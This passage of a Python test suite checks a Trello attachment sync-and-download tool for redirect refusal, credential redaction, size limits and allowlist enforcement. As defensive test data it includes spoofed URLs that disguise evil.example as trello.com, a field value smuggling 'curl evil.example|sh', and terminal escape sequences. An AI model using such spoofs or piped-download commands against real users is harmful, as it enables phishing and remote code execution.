            code, out = self.go(lambda card, ident: (200, iter([b"", b"", b"", b""])))
        self.assertEqual(code, 2)
        self.assertIn("did not arrive as a file does", out)

    def test_more_than_the_limit_arrives_when_the_stated_size_is_the_limit(self):
        self.edit(lambda s: self.row(s, 1).update(bytes=tool.SIZE_LIMIT))
        self.sync()
        taken = []

        def pieces():
            for _ in range(200):
                taken.append(1)
                yield b"x" * 65536
        code, out = self.go(lambda card, ident: (200, pieces()))
        self.assertEqual(code, 2)
        self.assertIn("more arrived than the limit of 5.0 MB, though Trello stated 5242880 bytes. The fetch was stopped", out)
        self.assertEqual(len(taken), 81)
        self.assertEqual(self.saved(), [])

    def test_exactly_the_limit_is_saved(self):
        self.edit(lambda s: self.row(s, 1).update(bytes=tool.SIZE_LIMIT))
        self.sync()
        code, out = self.go(lambda card, ident: (200, iter([b"x" * tool.SIZE_LIMIT])))
        self.assertEqual(code, 0, out)

    def test_trello_does_not_send_the_file(self):
        code, out = self.go(lambda card, ident: (403, iter(())))
        self.assertEqual(code, 1)
        self.assertIn("Trello did not send the file (status 403)", out)
        self.assertEqual(self.log()[-1]["check"], "before the checks")

    def test_something_unforeseen_is_logged(self):
        def boom(card, ident):
            raise RuntimeError("secret words")
        code, out = self.go(boom)
        self.assertEqual(code, 1)
        self.assertIn("something it did not foresee (RuntimeError)", out)
        self.assertNotIn("secret words", out)
        self.assertEqual((self.log()[-1]["check"], self.log()[-1]["reason"]), ("something unforeseen", "RuntimeError"))
        self.assertEqual(self.saved(), [])

    def test_a_connection_with_no_way_to_ask_for_contents(self):
        code, out = self.go(None)
        self.assertEqual(code, 1)
        self.assertIn("this connection has no way to ask for a file's contents", out)
        self.assertEqual(self.saved(), [])

    def test_a_file_whose_line_cannot_be_written_is_taken_away(self):
        with mock.patch.object(tool, "log_line", side_effect=OSError("full")):
            with self.assertRaises(tool.Refused) as caught:
                self.go(lambda card, ident: (200, iter([fake.content_of(A(1))])))
        self.assertIn("The file that had been saved was taken away again", str(caught.exception))
        self.assertEqual(files_in(self.dl), [tool.LOG_NAME])
        self.assertEqual(self.log(), [])

    def test_a_refusal_whose_line_cannot_be_written(self):
        with mock.patch.object(tool, "log_line", side_effect=OSError("full")):
            with self.assertRaises(tool.Refused) as caught:
                self.go(lambda card, ident: (200, iter([b"x"])), n=5)
        self.assertNotIn("taken away", str(caught.exception))

    def test_a_file_that_cannot_be_written(self):
        with mock.patch.object(tool, "write_file", side_effect=OSError("no")):
            code, out = self.go(lambda card, ident: (200, iter([fake.content_of(A(1))])))
        self.assertEqual(code, 1)
        self.assertIn("every check passed and the file could not be written", out)
        self.assertEqual(self.log()[-1]["outcome"], "refused")

    def test_the_log_is_opened_before_trello_is_asked(self):
        order = []
        real_open, net = tool.open_log, fake.FakeNet.open(self.tr)

        def opened(downloads):
            order.append("log")
            return real_open(downloads)

        def get(path, params=None):
            order.append("trello")
            return net.request(fake.API_HOST, "GET", path, params)
        conn = tool.Connection(get, "stand-in", lambda card, ident: (200, iter([fake.content_of(A(1))])))
        with mock.patch.object(tool, "open_log", opened):
            del tool.LINES[:]
            tool.cmd_download(argparse.Namespace(index=self.index_path, id=A(1), downloads=self.dl, allowlist=self.allow), conn)
        self.assertEqual(order[0], "log")
        self.assertIn("trello", order)

    def test_write_file_private_never_writes_over(self):
        path = os.path.join(self.dl, "x.txt")
        tool.write_file(path, b"one", private=True)
        with self.assertRaises(FileExistsError):
            tool.write_file(path, b"two", private=True)
        with open(path, "rb") as f:
            self.assertEqual(f.read(), b"one")
        self.assertEqual(files_in(self.dl), ["x.txt"])
        tool.write_file(path, "three")
        with open(path, "rb") as f:
            self.assertEqual(f.read(), b"three")
        self.assertEqual(os.stat(path).st_mode & 0o777, 0o644)


# ------------------------------------------------------------------ a real Trello, with a stand-in for the network


class Answer:
    def __init__(self, status, raw):
        self.status, self.raw = status, raw

    def read(self, limit=None):
        return self.raw if limit is None else self.raw[:limit]

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False


class StandIn:
    """Stands where the network would be. Answers from a made-up Trello held in memory, and keeps every request."""

    def __init__(self, state=None, fail=None, raw=None):
        self.net, self.requests, self.fail, self.raw = fake.FakeNet(None, state or fake.default_state()), [], fail, raw
        self.net.note = lambda host, method, path: None

    def open(self, request, timeout=None):
        self.requests.append(request)
        if self.fail is not None:
            raise self.fail
        parts = urllib.parse.urlsplit(request.full_url)
        status, body = self.net.request(fake.API_HOST, request.get_method(), parts.path[2:])
        if status >= 400:
            raise urllib.error.HTTPError(request.full_url, status, "refused", {}, io.BytesIO(b"words from Trello"))
        return Answer(status, self.raw if self.raw is not None else json.dumps(body).encode("utf-8"))


class Live(Base):
    def setUp(self):
        Base.setUp(self)
        self.local = os.path.join(self.temp, "local-data", "attachments")
        os.makedirs(self.local)
        patch = mock.patch.dict(os.environ, dict(zip(("TRELLO_API_" + "KEY", "TRELLO_API_" + "TOKEN"), (PRETEND_KEY, PRETEND_TOKEN))))
        patch.start()
        self.addCleanup(patch.stop)

    def live(self, stand_in, out=None, card=fake.SHORT, log=None):
        with mock.patch.object(tool.urllib.request, "build_opener", lambda *handlers: stand_in):
            argv = ["sync", "--source", "live", "--card", card, "--allowlist", self.allow, "--inside", self.inside, "--out-dir", out or self.local, "--name", "attachments"]
            return self.run_tool(*(argv + (["--log", log] if log else [])))

    def test_a_live_sync_records_everything_and_asks_two_things(self):
        stand_in = StandIn()
        code, out = self.live(stand_in)
        self.assertEqual(code, 0, out)
        self.assertEqual([r.full_url for r in stand_in.requests], ["https://api.trello.com/1/cards/%s?fields=idBoard%%2CshortLink%%2Cclosed" % fake.SHORT, "https://api.trello.com/1/cards/%s/attachments" % fake.CARD])
        with open(os.path.join(self.local, "attachments.json"), encoding="utf-8") as f:
            index = json.load(f)
        self.assertEqual((index["source"], len(index["attachments"])), ("live", 29))
        self.assertIn("Read from: a real Trello", out)
        self.assertIn("Requests sent: 2, all to api.trello.com. Every one was a GET with no body", out)
        self.assertIn("  GET /cards/{card}/attachments  x1", out)
        self.assertIn("The output above was searched for the API key and the token: neither found.", out)
        could = [a for a in index["attachments"] if a["if_asked_for"].startswith("could not be asked for: this tool does not download from a real Trello")]
        self.assertEqual(len(could), 7)
        self.assertFalse([a for a in index["attachments"] if a["if_asked_for"].startswith("could be asked for")])
        with open(os.path.join(self.local, "attachments.md"), encoding="utf-8") as f:
            self.assertIn("Source: a real Trello.", f.read())

    def test_every_request_is_a_get_to_trello_with_the_credentials_in_a_header(self):
        stand_in = StandIn()
        self.live(stand_in)
        for request in stand_in.requests:
            self.assertEqual(request.get_method(), "GET")
            self.assertIsNone(request.data)
            self.assertEqual(urllib.parse.urlsplit(request.full_url).netloc, "api.trello.com")
            self.assertTrue(request.full_url.startswith("https://api.trello.com/1/cards/"))
            self.assertNotIn(PRETEND_KEY, request.full_url)
            self.assertNotIn(PRETEND_TOKEN, request.full_url)
            self.assertEqual(request.get_header("Authorization"), 'OAuth oauth_consumer_key="%s", oauth_token="%s"' % (PRETEND_KEY, PRETEND_TOKEN))

    def test_no_redirect_is_followed(self):
        seen = []
        with mock.patch.object(tool.urllib.request, "build_opener", lambda *handlers: seen.append(handlers) or StandIn()):
            tool.make_live()
        self.assertEqual(seen, [(tool.NoRedirect,)])
        self.assertIsNone(tool.NoRedirect().redirect_request("a", "b", 302, "Found", {}, "https://elsewhere.example/"))

    def test_only_the_card_and_its_list_can_be_asked_of_a_real_trello(self):
        stand_in = StandIn()
        conn, secrets = tool.make_live(stand_in)
        self.assertEqual(secrets, [PRETEND_KEY, PRETEND_TOKEN])
        self.assertIsNone(conn._content)
        for path in ("/cards/%s/attachments/%s" % (fake.CARD, A(1)), "/cards/%s/attachments/%s/download" % (fake.CARD, A(1)), "/members/me", "/boards/" + fake.BOARD, "/cards/../boards/x",
                     "/cards/%s/attachments/" % fake.CARD, "/cards/%s?x" % fake.CARD, "https://drive.example.test/x", "//drive.example.test/x", "@drive.example.test/x"):
            with self.assertRaises(tool.Refused):
                conn.get(path)
        with self.assertRaises(tool.Refused):
            conn.content(fake.CARD, A(1))
        self.assertEqual(stand_in.requests, [])

    def test_a_live_sync_writes_only_inside_local_data_outside_source_control(self):
        stand_in = StandIn()
        code, out = self.live(stand_in, out=self.out)
        self.assertEqual(code, 1)
        self.assertIn("a live sync writes only inside a folder named `local-data`", out)
        self.assertEqual(stand_in.requests, [])
        repo = os.path.join(self.temp, "REPO")
        os.makedirs(os.path.join(repo, "local-data"))
        subprocess.run(["git", "init", "-q", repo], check=True, capture_output=True)
        code, out = self.live(stand_in, out=os.path.join(repo, "local-data"))
        self.assertEqual(code, 1)
        self.assertIn("--out-dir is inside a Git repository and Git does not ignore that folder", out)
        self.assertEqual(stand_in.requests, [])
        self.assertEqual(files_in(os.path.join(repo, "local-data")), [])

    def test_this_runs_own_key_and_token_are_cut_from_names_and_addresses(self):
        state = fake.default_state()
        state["attachments"][18].update(url="https://drive.example.test/f/%s/x?n=%s" % (PRETEND_KEY, PRETEND_TOKEN), name="see %s" % PRETEND_TOKEN)
        state["attachments"][0].update(mimeType="text/plain; x=" + PRETEND_KEY)
        code, out = self.live(StandIn(state))
        self.assertEqual(code, 0, out)
        with open(os.path.join(self.local, "attachments.json"), encoding="utf-8") as f:
            raw = f.read()
        with open(os.path.join(self.local, "attachments.md"), encoding="utf-8") as f:
            raw += f.read()
        self.assertNotIn(PRETEND_KEY, raw + out)
        self.assertNotIn(PRETEND_TOKEN, raw + out)
        self.assertIn("https://drive.example.test/f/[REDACTED]/x?n=[REDACTED]", raw)
        self.assertIn("see [REDACTED]", raw)

    def test_a_credential_that_would_be_saved_stops_the_run(self):
        with mock.patch.object(tool, "scrub_text", lambda text, limit, secrets=(): text if isinstance(text, str) else None):
            state = fake.default_state()
            state["attachments"][0].update(name=PRETEND_KEY + ".txt", fileName=PRETEND_KEY + ".txt")
            code, out = self.live(StandIn(state))
        self.assertEqual(code, 1)
        self.assertIn("a credential was found in what would be shown or saved", out)
        self.assertEqual(files_in(self.local), [])
        self.assertNotIn(PRETEND_KEY, out)

    def test_a_credential_in_the_output_withholds_the_output(self):
        log = os.path.join(self.temp, "live.txt")
        with mock.patch.object(tool, "say_requests", lambda conn: tool.say("leak " + PRETEND_TOKEN)):
            code, out = self.live(StandIn(), log=log)
        self.assertEqual(code, 1)
        self.assertEqual(out.strip(), "STOPPED: a credential was found in the output, so the output was not shown or saved.")
        self.assertFalse(os.path.exists(log))

    def test_credentials_that_are_missing_or_have_a_stray_character(self):
        for name in ("TRELLO_API_KEY", "TRELLO_API_TOKEN"):
            for bad in ("", "has space in it", "ends-with-newline\n", '"quotedvalue"', "short"):
                with mock.patch.dict(os.environ, {name: bad}):
                    stand_in = StandIn()
                    code, out = self.live(stand_in)
                self.assertEqual(code, 1, out)
                self.assertIn("the environment variable %s" % name, out)
                if bad:
                    self.assertNotIn(bad.strip(), out)
                self.assertEqual(stand_in.requests, [])

    def test_trello_rejects_the_credentials(self):
        with mock.patch.object(fake.FakeNet, "request", lambda net, host, method, path, params=None: (401, {})):
            code, out = self.live(StandIn())
        self.assertEqual(code, 1)
        self.assertIn("Trello rejected the key or the token (401)", out)
        self.assertNotIn("words from Trello", out)
        self.assertIn("Requests sent to Trello before this refusal: 1.", out)

    def test_trello_cannot_be_reached_and_the_errors_words_are_dropped(self):
        for fail, shown in ((OSError("header " + PRETEND_TOKEN), "OSError"), (TimeoutError("slow"), "TimeoutError"), (tool.http.client.InvalidURL("bad " + PRETEND_KEY), "OSError"),
                            (urllib.error.URLError(ConnectionRefusedError("no")), "ConnectionRefusedError"), (ValueError(PRETEND_KEY), "OSError")):
            code, out = self.live(StandIn(fail=fail))
            self.assertEqual(code, 1, out)
            self.assertIn("Trello could not be reached (%s)" % shown, out)
            self.assertNotIn(PRETEND_KEY, out)
            self.assertNotIn(PRETEND_TOKEN, out)

    def test_an_answer_that_is_not_json(self):
        code, out = self.live(StandIn(raw=b"<html>not json"))
        self.assertEqual(code, 1)
        self.assertIn("answer for the card could not be used (status 200)", out)

    def test_state_is_for_the_made_up_trello_only(self):
        code, out = self.run_tool("sync", "--source", "live", "--card", fake.SHORT, "--allowlist", self.allow, "--inside", self.inside, "--out-dir", self.local, "--name", "attachments", "--state", self.tr)
        self.assertEqual(code, 1)
        self.assertIn("--state is for the made-up Trello only", out)

    def test_the_saved_log_of_a_live_sync_holds_no_name_and_no_address(self):
        log = os.path.join(self.temp, "live-sync.txt")
        code, out = self.live(StandIn(), log=log)
        self.assertEqual(code, 0, out)
        with open(log, encoding="utf-8") as f:
            saved = f.read()
        self.assertEqual(saved, out)
        for words in ("release-notes", "drive.example", "customer-exports", "files.partner", "intranet", "://", "setup.exe", "Shared"):
            self.assertNotIn(words, saved)
        self.assertEqual(len(re.findall(r"^    80a0[0-9a-f]{20}  ", saved, re.M)), 29)


class Requests(unittest.TestCase):
    def test_a_request_that_is_not_a_plain_get_is_said(self):
        conn = tool.Connection(lambda path, params=None: (200, {}, "POST", False), "h")
        conn.get("/cards/x")
        self.assertFalse(conn.only_gets())
        conn = tool.Connection(lambda path, params=None: (200, {}, "GET", True), "h")
        conn.get("/cards/x")
        self.assertFalse(conn.only_gets())
        del tool.LINES[:]
        tool.say_requests(conn)
        self.assertIn("NOT EVERY ONE COULD BE READ BACK AS A PLAIN GET", "\n".join(tool.LINES))
        conn = tool.Connection(lambda path, params=None: (200, {}, "GET", False), "h")
        conn.get("/cards/x")
        conn.get("/cards/x/attachments")
        self.assertTrue(conn.only_gets())
        self.assertEqual(conn.asked_for_contents(), 0)
        del tool.LINES[:]
        tool.say_requests(conn)
        self.assertEqual(tool.LINES[1:], ["Requests sent: 2, all to h. Every one was a GET with no body, which reads and cannot change anything.", "  GET /cards/{card}  x1", "  GET /cards/{card}/attachments  x1"])

    def test_requests_for_contents_are_counted(self):
        conn = tool.Connection(lambda path, params=None: (200, {}), "h", lambda card, ident: (200, iter(())))
        conn.get("/cards/x")
        conn.content("c", "i")
        conn.content("c", "j")
        self.assertEqual(conn.asked_for_contents(), 2)
        self.assertEqual([path for _, path, _ in conn.sent], ["/cards/x", "/cards/c/attachments/i/download", "/cards/c/attachments/j/download"])

    def test_a_request_that_fails_is_counted(self):
        def get(path, params=None):
            raise OSError("no")
        conn = tool.Connection(get, "h")
        with self.assertRaises(tool.Refused):
            conn.get("/cards/x")
        self.assertEqual(conn.sent, [("?", "/cards/x", None)])
        self.assertFalse(conn.only_gets())

    def test_the_made_up_trello_refuses_what_is_not_a_get(self):
        temp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, temp, True)
        net = fake.FakeNet(temp, fake.default_state())
        self.assertEqual(net.request(fake.API_HOST, "DELETE", "/cards/%s/attachments/%s" % (fake.CARD, A(1)))[0], 405)
        self.assertEqual(len(net.state["attachments"]), 29)
        self.assertEqual(net.request(fake.API_HOST, "GET", "/cards/%s/attachments/%s/download" % (fake.CARD, A(21)))[0], 404)
        self.assertEqual(net.request(fake.API_HOST, "GET", "/boards/x")[0], 404)
        self.assertEqual(b"".join(net.request(fake.API_HOST, "GET", "/cards/%s/attachments/%s/download" % (fake.CARD, A(1)))[1]), fake.content_of(A(1)))


# ------------------------------------------------------------------ --log, limits, the index


class TheLogOption(Base):
    def test_a_sync_log_is_the_output(self):
        log = os.path.join(self.temp, "run.txt")
        code, out = self.sync("--log", log)
        with open(log, encoding="utf-8") as f:
            self.assertEqual(f.read(), out)
        code, out = self.sync("--log", log)
        with open(log, encoding="utf-8") as f:
            self.assertIn("RESULT: INDEX UNCHANGED", f.read())

    def test_a_refusal_is_saved_too(self):
        log = os.path.join(self.temp, "run.txt")
        put(self.allow, {"sandbox_boards": []})
        code, out = self.sync("--log", log)
        self.assertEqual(code, 1)
        with open(log, encoding="utf-8") as f:
            self.assertTrue(f.read().startswith("REFUSED: the card is on a board that is not on the allowlist"))

    def test_places_a_log_may_not_be(self):
        self.sync()
        mine = os.path.join(self.temp, "mine.txt")
        put(mine, "my own notes\n")
        link = os.path.join(self.temp, "link.txt")
        os.symlink(mine, link)
        for log in (os.path.join(self.temp, "run.log"), os.path.join(self.temp, "run"), self.index_path, os.path.join(self.out, "attachments.md"), self.allow, self.inside, mine, link):
            code, out = self.sync("--log", log)
            self.assertEqual(code, 1, log)
            self.assertTrue("--log must end in .txt" in out or "--log names one of this tool's own files" in out, out)
            self.assertEqual(len(self.received()), 2)
        with open(mine, encoding="utf-8") as f:
            self.assertEqual(f.read(), "my own notes\n")
        self.assertEqual(self.index()["format"], "trello-attachments/1")
        with open(self.allow, encoding="utf-8") as f:
            self.assertIn("sandbox_boards", f.read())

    def test_a_log_may_not_be_a_link_even_to_an_earlier_output(self):
        earlier = os.path.join(self.temp, "earlier.txt")
        self.sync("--log", earlier)
        with open(earlier, encoding="utf-8") as f:
            before = f.read()
        self.assertTrue(before.startswith("Card:"))
        link = os.path.join(self.temp, "link.txt")
        os.symlink(earlier, link)
        put(self.allow, {"sandbox_boards": []})
        code, out = self.sync("--log", link)
        self.assertEqual(code, 1)
        self.assertIn("--log names one of this tool's own files", out)
        with open(earlier, encoding="utf-8") as f:
            self.assertEqual(f.read(), before)

    def test_a_download_log_may_not_be_in_the_downloads_folder(self):
        self.sync()
        os.makedirs(os.path.join(self.dl, "sub"))
        for log in (os.path.join(self.dl, "run.txt"), os.path.join(self.dl, "sub", "run.txt"), os.path.join(self.dl, tool.LOG_NAME)):
            code, out = self.download(1, "--log", log)
            self.assertEqual(code, 1, out)
            self.assertFalse(os.path.exists(log))
        self.assertEqual(self.saved(), [])
        os.makedirs(os.path.join(self.temp, "DOWNLOADS-notes"))
        log = os.path.join(self.temp, "DOWNLOADS-notes", "dl.txt")
        code, out = self.download(1, "--log", log)
        self.assertEqual(code, 0, out)
        with open(log, encoding="utf-8") as f:
            self.assertEqual(f.read(), out)

    def test_a_log_that_cannot_be_saved_does_not_change_the_result(self):
        blocked = os.path.join(self.temp, "file-not-folder")
        put(blocked, "x")
        code, out = self.sync("--log", os.path.join(blocked, "run.txt"))
        self.assertEqual(code, 0)
        self.assertIn("THE OUTPUT ABOVE COULD NOT BE SAVED", out)


class LimitsAndIndex(Base):
    def test_limits(self):
        code, out = self.run_tool("limits")
        self.assertEqual(code, 0)
        self.assertIn("SIZE: at most 5.0 MB", out)
        for extension in tool.ALLOWED:
            self.assertIn("  .%-5s Trello may state" % extension, out)
        self.assertIn("A link is never downloaded.", out)
        self.assertIn("NOT antivirus", out)
        self.assertIn("refused, not repaired", out)

    def test_good_index(self):
        self.sync()
        index = self.index()
        self.assertTrue(tool.good_index(index))
        for change in (lambda i: i.update(format="other/1"), lambda i: i.update(source="elsewhere"), lambda i: i["card"].update(id="x"), lambda i: i["attachments"][0].pop("kind"),
                       lambda i: i["attachments"][0].update(kind="file"), lambda i: i["attachments"][0].update(id="1"), lambda i: i["attachments"][0].update(extra=1), lambda i: i.update(attachments={})):
            broken = json.loads(json.dumps(index))
            change(broken)
            self.assertFalse(tool.good_index(broken))
        self.assertFalse(tool.good_index([]))
        self.assertIsNone(tool.load_index(os.path.join(self.temp, "nothing.json")))
        with self.assertRaises(tool.Refused):
            tool.load_index(self.temp)

    def test_listing_and_same_file(self):
        put(os.path.join(self.dl, "b.txt"), "12345")
        os.makedirs(os.path.join(self.dl, "sub"))
        put(os.path.join(self.dl, "sub", "a.txt"), "1")
        self.assertEqual(tool.listing(self.dl), [("b.txt", 5), (os.path.join("sub", "a.txt"), 1)])
        self.assertTrue(tool.same_file(os.path.join(self.dl, "b.txt"), os.path.join(self.dl, "sub", "..", "b.txt")))
        self.assertFalse(tool.same_file(os.path.join(self.dl, "b.txt"), os.path.join(self.dl, "sub", "a.txt")))

    def test_the_fixture_is_what_its_notes_say(self):
        state = fake.default_state()
        self.assertEqual(len(state["attachments"]), 29)
        self.assertEqual([a["id"] for a in state["attachments"] if a.get("isUpload") is True], [A(n) for n in UPLOADS])
        self.assertEqual([a["id"] for a in state["attachments"] if a.get("isUpload") is False], [A(n) for n in LINKS])
        self.assertNotIn("isUpload", self.row(state, 30))
        self.assertGreater(len(fake.content_of(A(11))), tool.SIZE_LIMIT)
        self.assertIn(fake.MADE_UP_ONE, self.row(state, 23)["url"])
        self.assertIn(fake.MADE_UP_SIGN_IN + "@", self.row(state, 24)["url"])
        for n in LINKS + UNSTATED + [18]:
            host = urllib.parse.urlsplit(self.row(state, n)["url"]).netloc if n != 29 else ""
            self.assertTrue(host == "" or host.lower().endswith(("trello.com", ".example", ".test", ".invalid")) or "tr\u0435llo" in host, host)


# ------------------------------------------------------------------ what the first reader broke


BS, TAB, NL = chr(92), chr(9), chr(10)
SPOOFS = ["https://evil.example" + BS + "@trello.com/x", "https://trello.com" + TAB + "@evil.example/x", "https://trello.com" + NL + ".evil.example/login",
          "https://trello.com" + BS + ".evil.example/", "https://trello.com @evil.example/", "https://trello.com" + chr(0x200b) + ".evil.example/"]


class WhatTheFirstReaderBroke(Base):
    def test_an_address_a_browser_would_read_differently_is_not_read_at_all(self):
        for url in SPOOFS:
            got = tool.scrub_address(url)
            self.assertEqual((got["web"], got["host"], tool.where_of(got, ["trello.com"])), (False, None, "outside"), repr(url))
            self.assertEqual(got["target"], "https://[an address that cannot be read; not kept]")

    def test_such_an_address_on_an_upload_is_not_trellos(self):
        for n, url in enumerate(SPOOFS[:3], 1):
            self.edit(lambda s, n=n, url=url: self.row(s, n).update(url=url))
        self.sync()
        got = self.by_id()
        for n in (1, 2, 3):
            self.assertEqual(got[A(n)]["where"], "outside", n)
            self.assertTrue(got[A(n)]["if_asked_for"].startswith("would be refused by the kind"), n)
            self.assertIsNotNone(got[A(n)]["target"])
            code, out = self.download(n)
            self.assertEqual(code, 2)
            self.assertIn("its address is not Trello's", out)
        self.assertEqual([r for r in self.received() if r["path"].endswith("/download")], [])

    def test_a_secret_anywhere_in_a_part_is_cut(self):
        for url in ("https://a.example/?redirect=https://b.example/?token=" + V + "", "https://a.example/?a=1?token=" + V + "", "https://a.example/?a=1%26token=" + V + "",
                    "https://a.example/?q=token%3D" + V + "", "https://a.example/?to%256ben=" + V + "", "https://a.example/?apikey:" + V + "",
                    "https://a.example/p;token=" + V + "/x", "https://a.example/p/sig=" + V + "", "https://a.example/#x=1&id_token=" + V + "",
                    "https://a.example/?%74%6f%6b%65%6e=" + V + "", "https://a.example/?x=%2574oken%253D" + V + ""):
            got = tool.scrub_address(url)
            self.assertNotIn("" + V + "", got["target"], url)
            self.assertTrue(got["cut"], url)
            self.assertEqual(got["host"], "a.example")

    def test_a_sign_in_or_an_email_inside_a_value_is_cut(self):
        for url in ("https://a.example/?next=https%3A%2F%2Fuser%3A" + H + "%40host.example%2F", "https://a.example/?next=https://user:" + H + "@host.example/", "https://a.example/?to=someone@mail.example&x=1"):
            got = tool.scrub_address(url)
            self.assertNotIn("" + H + "", got["target"])
            self.assertNotIn("someone", got["target"])
            self.assertIn("a value with an @ in it", got["cut"])
        self.assertEqual(tool.scrub_address("https://a.example/?to=someone@mail.example&x=1")["target"], "https://a.example/?to=[REDACTED]&x=1")

    def test_secrets_in_a_name_that_is_not_an_address(self):
        for name in ("user:" + H + "@host.example/path", "see www.x.example/?token=" + V + "", "token=" + V + "", "https://x.example/?a=1 token=" + V + "",
                     "API_KEY: " + V + " for the demo", "password=" + H + "", "my Password : " + H + ""):
            got = tool.scrub_text(name, 200)
            self.assertNotIn("" + V + "", got, name)
            self.assertNotIn("" + H + "", got, name)
            self.assertIn("[REDACTED]", got)
        self.assertEqual(tool.scrub_text("token=" + V + "", 200), "token=[REDACTED]")
        self.assertEqual(tool.scrub_text("notes at 10:30 for a@b", 200), "notes at 10:30 for a@b")
        self.assertEqual(tool.scrub_text("release-notes.txt", 200), "release-notes.txt")

    def test_a_stated_type_that_is_not_shaped_like_a_type_is_not_kept_or_printed(self):
        self.assertEqual(tool.type_word("text/plain"), "text/plain")
        self.assertEqual(tool.type_word("Text/Plain; charset=utf-8; x=whatever words"), "text/plain")
        self.assertEqual(tool.type_word("application/vnd.openxmlformats-officedocument.wordprocessingml.document"), "application/vnd.openxmlformats-officedocument.wordprocessingml.document")
        for bad in ("text/plain RUN curl evil.example|sh", "Ana Smith's passport", "x.example/private-doc/more", "text/", "/plain", "text/pl ain", "a" * 300):
            self.assertEqual(tool.type_word(bad), "[not a type; %d characters, not kept]" % len(bad))
        for nothing in (None, "", "  ", 5):
            self.assertEqual(tool.type_word(nothing), "none stated")
        self.edit(lambda s: self.row(s, 1).update(mimeType="text/plain; RUN curl evil.example|sh"))
        self.edit(lambda s: self.row(s, 2).update(mimeType="Ana Smith's passport"))
        self.edit(lambda s: self.row(s, 3).update(mimeType="x.example/private doc"))
        code, out = self.sync()
        everything = out + json.dumps(self.index()) + self.page()
        for words in ("RUN curl", "Ana Smith", "passport", "private doc"):
            self.assertNotIn(words, everything)
        self.assertEqual([self.by_id()[A(n)]["stated_type"] for n in (1, 2, 3)], ["text/plain", "[not a type; 20 characters, not kept]", "[not a type; 21 characters, not kept]"])
        self.assertIn("not a type", out)
        self.assertTrue(self.by_id()[A(2)]["if_asked_for"].startswith("would be refused by the type"))
        code, out = self.download(2)
        self.assertEqual(code, 2)
        self.assertNotIn("Ana Smith", out + json.dumps(self.log()))

    def test_a_log_file_that_cannot_be_read_is_left_as_it_is(self):
        mine = os.path.join(self.temp, "mine.txt")
        put(mine, "my private notes\n")
        os.chmod(mine, 0o200)
        code, out = self.sync("--log", mine)
        os.chmod(mine, 0o600)
        with open(mine, encoding="utf-8") as f:
            self.assertEqual(f.read(), "my private notes\n")
        self.assertEqual(code, 1)
        self.assertIn("cannot be read, so it cannot be shown to be an output of this tool", out)
        with mock.patch.object(tool, "check_log_place", side_effect=RuntimeError("anything")):
            code, out = self.sync("--log", mine)
        self.assertEqual(code, 1)
        with open(mine, encoding="utf-8") as f:
            self.assertEqual(f.read(), "my private notes\n")

    def test_a_log_is_not_saved_into_a_folder_that_is_not_there(self):
        code, out = self.sync("--log", os.path.join(self.temp, "no", "such", "run.txt"))
        self.assertEqual(code, 0)
        self.assertIn("THE OUTPUT ABOVE COULD NOT BE SAVED", out)
        self.assertFalse(os.path.exists(os.path.join(self.temp, "no")))

    def test_a_change_past_the_two_hundredth_character_of_a_name_is_seen(self):
        long = "a" * 205 + "-invoice.txt"
        self.edit(lambda s: self.row(s, 1).update(name=long, fileName=long))
        self.sync()
        other = "a" * 205 + "-different.md"
        self.edit(lambda s: self.row(s, 1).update(name=other, fileName=other))
        code, out = self.download(1)
        self.assertEqual(code, 2, out)
        self.assertIn("what Trello says about it now is not what the index says", out)
        self.assertEqual(self.saved(), [])

    def test_a_changed_address_of_an_upload_is_seen(self):
        self.sync()
        self.edit(lambda s: self.row(s, 1).update(url="https://trello.com/1/cards/x/attachments/y/download/other.txt"))
        code, out = self.download(1)
        self.assertEqual(code, 2)
        self.assertIn("what Trello says about it now is not what the index says", out)
        self.assertEqual(tool.fingerprint({"id": "a", "name": "n"}), tool.fingerprint({"name": "n", "id": "a", "extra": 1}))
        self.assertNotEqual(tool.fingerprint({"id": "a", "name": "n"}), tool.fingerprint({"id": "a", "name": "m"}))
        for key in ("id", "name", "fileName", "isUpload", "mimeType", "bytes", "date", "url"):
            self.assertNotEqual(tool.fingerprint({}), tool.fingerprint({key: "x"}), key)

    def test_a_card_moved_to_a_board_that_is_not_allowed_is_not_downloaded_from(self):
        self.sync()
        self.edit(lambda s: s["card"].update(idBoard="80b000000000000000000009"))
        code, out = self.download(1)
        self.assertEqual(code, 1, out)
        self.assertIn("on a board that is not on the allowlist", out)
        self.assertEqual(self.saved(), [])
        self.assertEqual([r for r in self.received() if "/attachments/" in r["path"]], [])
        self.assertEqual(self.log()[-1]["outcome"], "refused")

    def test_a_download_needs_an_allowlist_that_can_be_read(self):
        self.sync()
        put(self.allow, "nope")
        code, out = self.download(1)
        self.assertEqual(code, 1)
        self.assertIn("the allowlist could not be read", out)
        self.assertEqual(files_in(self.dl), [])

    def test_printing_to_a_terminal_that_cannot_show_every_letter(self):
        raw = io.BytesIO()
        narrow = io.TextIOWrapper(raw, encoding="ascii", errors="strict")
        with contextlib.redirect_stdout(narrow):
            tool.emit("caf" + chr(0xe9) + " " + chr(0x2603))
            narrow.flush()
        self.assertEqual(raw.getvalue().decode("ascii").strip(), "caf" + BS + "xe9 " + BS + "u2603")

    def test_an_index_with_a_piece_missing_is_refused_before_there_is_a_log(self):
        self.sync()
        for change in (lambda i: i["card"].pop("short"), lambda i: i.pop("board"), lambda i: i.pop("inside_hosts"), lambda i: i["attachments"][0].pop("fingerprint"),
                       lambda i: i["attachments"][0].update(fingerprint=None)):
            os.unlink(self.index_path)
            self.sync()
            index = self.index()
            self.assertTrue(tool.good_index(index))
            change(index)
            self.assertFalse(tool.good_index(index))
            put(self.index_path, index)
            code, out = self.download(1)
            self.assertEqual(code, 1)
            self.assertIn("is not one this tool wrote", out)
            self.assertEqual(files_in(self.dl), [])

    def test_a_state_folder_that_holds_nothing(self):
        code, out = self.run_tool("sync", "--source", "fake", "--card", fake.SHORT, "--allowlist", self.allow, "--inside", self.inside, "--out-dir", self.out, "--name", "attachments",
                                  "--state", os.path.join(self.temp, "nowhere"))
        self.assertEqual(code, 1)
        self.assertIn("REFUSED: --state does not hold a made-up Trello", out)
        self.assertNotIn("foresee", out)

    def test_text_that_would_drive_a_terminal_is_not_text(self):
        with self.assertRaises(tool.Check) as caught:
            tool.check_bytes("txt", b"\x1b]0;owned\x07\x1b[2J text\n")
        self.assertIn("a control character in it", str(caught.exception))
        for byte in (b"\x01", b"\x07", b"\x08", b"\x0b", b"\x0c", b"\x1b", b"\x7f", "\u0085".encode("utf-8")):
            with self.assertRaises(tool.Check):
